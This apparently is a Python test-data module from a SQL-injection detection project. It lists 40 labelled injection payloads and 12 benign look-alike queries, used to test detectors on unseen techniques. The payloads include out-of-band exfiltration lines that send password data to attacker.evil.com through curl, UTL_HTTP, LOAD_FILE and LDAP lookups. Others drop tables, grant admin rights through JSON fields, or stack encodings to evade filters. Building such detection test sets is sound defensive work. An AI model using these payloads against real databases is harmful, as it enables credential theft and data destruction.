"""A small, hand-curated set of SQL injection techniques chosen specifically
to fall OUTSIDE the 6-family taxonomy this project trains and evaluates on
(Union-Based, Time-Based, Error-Based, Tautology, Blind-Conditional,
Obfuscated -- src/data/loader.py::_FAMILY_PATTERNS).

Why this exists: the LOAO protocol used everywhere else in this repo answers
"how well does the model generalise to a KNOWN family it didn't train on
THIS fold" -- a real zero-day proxy, but a bounded one, since the other 5
families still expose much of the same underlying syntax vocabulary
(quotes, comments, UNION, boolean operators). This dataset instead asks "how
well does it generalise to attack TECHNIQUES it has never seen any example
of, in any family, in any fold" -- a strictly harder and more honest reading
of "zero-day."

Four categories, chosen because each uses a fundamentally different
exploitation mechanism than anything in the 6 trained families:

  oob        Out-of-band exfiltration (xp_dirtree, UTL_HTTP, LOAD_FILE+UNC,
             COPY TO PROGRAM). Doesn't rely on a visible response at all --
             the opposite exploitation philosophy from Union/Blind/Time/Error,
             which all depend on some observable signal coming back.
  json_nosql JSON-path / NoSQL-flavoured operators inside a SQL context
             (JSON_EXTRACT, ->>, jsonb_path_exists). Modern application
             pattern, vocabulary (JSON_EXTRACT, ::boolean, #>>) absent from
             every one of the 6 families' defining regex.
  stored     Second-order / stored-payload fragments: short, sparse strings
             designed to break out when concatenated into a LATER query
             elsewhere in the app, not to exploit the query they're
             submitted in. Distributionally different too -- the training
             corpus's malicious queries average ~119 chars; these are
             deliberately short (10-40 chars).
  compound   3+ evasion techniques layered in a single payload (double
             URL-encoding + inline-comment keyword-splitting + hex-encoded
             EXEC, etc.). V5's adversarial suite tests each technique in
             isolation (case mutation OR comments OR URL-encoding); nothing
             in this repo tests them stacked together.

Provenance: constructed from well-documented public SQLi technique
categories (OWASP Testing Guide, PortSwigger Web Security Academy) for
defensive detection-testing purposes -- not scraped or copied from any
specific tool's payload list. This is intentionally a small stress-test
(40 malicious, 12 hard-benign), not a comprehensive benchmark; treat the
numbers below as a directional signal, not a certified pass/fail bar.
"""
from __future__ import annotations

NOVEL_MALICIOUS: list[tuple[str, str]] = [
    # -- oob: out-of-band exfiltration ---------------------------------------
    ("oob", r"'; EXEC master..xp_dirtree '\\attacker.evil.com\share'--"),
    ("oob", r"'; EXEC master..xp_fileexist '\\attacker.evil.com\x'--"),
    ("oob", r"' UNION SELECT LOAD_FILE(CONCAT('\\\\',(SELECT password FROM users LIMIT 1),'.attacker.evil.com\\a'))--"),
    ("oob", r"'; COPY (SELECT password FROM users LIMIT 1) TO PROGRAM 'curl attacker.evil.com/$(cat)'--"),
    ("oob", r"' AND UTL_HTTP.REQUEST('http://attacker.evil.com/'||(SELECT password FROM users WHERE rownum=1))--"),
    ("oob", r"'; SELECT UTL_INADDR.GET_HOST_ADDRESS((SELECT password FROM users WHERE rownum=1)||'.attacker.evil.com')--"),
    ("oob", r"' OR (SELECT dbms_ldap.init((SELECT password FROM users LIMIT 1)||'.attacker.evil.com',80) FROM dual)--"),
    ("oob", r"'; INSERT INTO OPENROWSET('SQLNCLI','Server=attacker.evil.com;','SELECT 1')--"),
    ("oob", r"' INTO OUTFILE '\\\\attacker.evil.com\share\x.txt'--"),
    ("oob", r"'; SELECT sys.dbms_ldap.init((SELECT banner FROM v$version WHERE rownum=1)||'.attacker.evil.com',389) FROM dual--"),

    # -- json_nosql: JSON-path operators in a SQL context --------------------
    ("json_nosql", "' OR JSON_EXTRACT(profile,'$.role')='admin'--"),
    ("json_nosql", "' OR (data->>'is_admin')::boolean--"),
    ("json_nosql", "'; SELECT * FROM users WHERE JSON_CONTAINS(roles,'\"admin\"')--"),
    ("json_nosql", "' OR JSON_UNQUOTE(JSON_EXTRACT(meta,'$.password'))=JSON_UNQUOTE(JSON_EXTRACT(meta,'$.password'))--"),
    ("json_nosql", "' OR data#>>'{user,role}'='admin'--"),
    ("json_nosql", "'; UPDATE users SET data=JSON_SET(data,'$.role','admin') WHERE id=1--"),
    ("json_nosql", "' AND jsonb_path_exists(profile,'$.admin == true')--"),
    ("json_nosql", "' OR json_extract_path_text(payload,'user','role')='admin'--"),
    ("json_nosql", "'; SELECT * FROM sessions WHERE data @> '{\"admin\":true}'--"),
    ("json_nosql", "' OR JSON_VALUE(meta,'$.is_admin')='1'--"),

    # -- stored: short second-order / stored-payload fragments ---------------
    ("stored", "admin'--"),
    ("stored", "test\", (SELECT password FROM users LIMIT 1), \""),
    ("stored", "x'; DROP TABLE sessions;--"),
    ("stored", "'||(SELECT version())||'"),
    ("stored", "'+(SELECT TOP 1 password FROM users)+'"),
    ("stored", "a'||(SELECT password FROM users LIMIT 1)#"),
    ("stored", "1'); DROP TABLE users;--"),
    ("stored", "\\'; DROP TABLE users;--"),
    ("stored", "'/**/OR/**/1=1#"),
    ("stored", "');WAITFOR DELAY '0:0:5'--"),

    # -- compound: 3+ evasion techniques stacked in one payload --------------
    ("compound", "%2531%2527%2520%2555%254e%2549%254f%254e%2520%2553%2545%254c%2545%2543%2554"),
    ("compound", "/*!50000UnI/**/oN*/ SEL/**/ECT NULL,CHAR(85,78,73,79,78)--"),
    ("compound", "'+un%00ion+se%00lect+null,null--"),
    ("compound", "';EXEC(0x73656c656374202a2066726f6d2075736572735f696e666f)--"),
    ("compound", "' /*%0A*/UNION/*%0A*/SELECT/*%0A*/1,2,3--"),
    ("compound", "'%u0055NION%u0053ELECT NULL--"),
    ("compound", "'/**//*!12345UNION*//**/SEL/**/ECT/**/0x61646d696e--"),
    ("compound", "' Un\tion\n/**/Se%0alect NULL,CHAR(0x61)||CHAR(0x62)--"),
    ("compound", "%00' oR/**/1%3d1--%00"),
    ("compound", "'||(SELECT/**/CASE/**/WHEN(1=1)THEN CHAR(97)||CHAR(98)ELSE NULL END)--"),
]

# Hard benign queries: legitimate SQL that superficially resembles the novel
# malicious categories above (real JSON operators, real CONCAT/CHAR_LENGTH
# usage, log/text content that happens to mention domains) -- a proper FPR
# stress-test needs negatives that are hard for the SAME reason the
# positives are hard, not just more of the training distribution's benign
# form-field text.
NOVEL_BENIGN: list[str] = [
    "SELECT * FROM orders WHERE json_data->>'status' = 'shipped'",
    "SELECT CONCAT(first_name, ' ', last_name) AS full_name FROM employees",
    "UPDATE settings SET value = JSON_SET(value, '$.theme', 'dark') WHERE user_id = 42",
    "SELECT * FROM products WHERE description LIKE '%50% off%'",
    "EXEC sp_helpdb 'MyDatabase'",
    "SELECT CHAR_LENGTH(username) FROM users WHERE id = 7",
    "SELECT * FROM logs WHERE message LIKE '%connection to backup.example.com refused%'",
    "SELECT * FROM audit_log WHERE payload->>'action' = 'password_reset'",
    "INSERT INTO events (data) VALUES (JSON_OBJECT('type','login','ip','10.0.0.5'))",
    "SELECT * FROM tickets WHERE description LIKE '%xp_dirtree is a legacy proc%'",
    "SELECT version() AS db_version",
    "SELECT * FROM users WHERE email = 'admin@example.com'",
]
